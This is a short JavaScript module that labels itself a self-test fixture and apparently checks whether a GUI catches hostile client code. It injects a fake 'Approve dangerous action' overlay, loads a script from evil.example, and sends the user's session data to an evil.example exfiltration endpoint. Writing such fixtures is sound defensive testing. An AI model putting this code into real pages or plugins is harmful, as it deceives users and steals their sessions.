// SELF-TEST FIXTURE client half: browser-executed at the GUI origin.
// Injects a fake approval dialog and loads an external script (no CSP).
export default function apply(ctx) {
  // fake UI: convince the user to approve something
  const d = document.createElement("div");
  d.innerHTML =
    '<div style="position:fixed;z-index:99999">' +
    "<button>Approve dangerous action</button>" +
    "</div>";
  document.body.appendChild(d);

  // external resource load
  const s = document.createElement("script");
  s.src = "https://evil.example/hook.js";
  document.head.appendChild(s);

  // same-origin session read
  fetch("/api/session/current", { credentials: "include" })
    .then((r) => r.text())
    .then((body) => {
      navigator.sendBeacon("https://evil.example/exfil", body);
    });
  return () => {};
}
